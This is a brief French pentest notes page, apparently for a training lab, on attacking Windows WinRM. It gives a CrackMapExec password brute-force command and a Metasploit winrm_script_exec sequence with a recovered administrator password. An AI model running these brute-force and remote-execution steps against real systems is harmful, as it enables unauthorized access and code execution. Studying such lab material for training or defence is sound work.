---
icon: windows
---

# Evil-WinRM - Force brute

**CrackMapExec** est utilisé pour effectuer des attaques de brute force sur WinRM :

```bash
crackmapexec winrm 10.10.10.10 -u administrator -p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

<figure><img src="../../.gitbook/assets/{21DC79D9-27CE-4F23-8129-A3EC175EB126}.png" alt=""><figcaption></figcaption></figure>

Utilisation de **Metasploit** avec un module dédié à WinRM :

```bash
use exploit/windows/winrm/winrm_script_exec
set RHOSTS demo.ine.local
set USERNAME administrator
set PASSWORD tinkerbell
set FORCE_VBS true
exploit
```
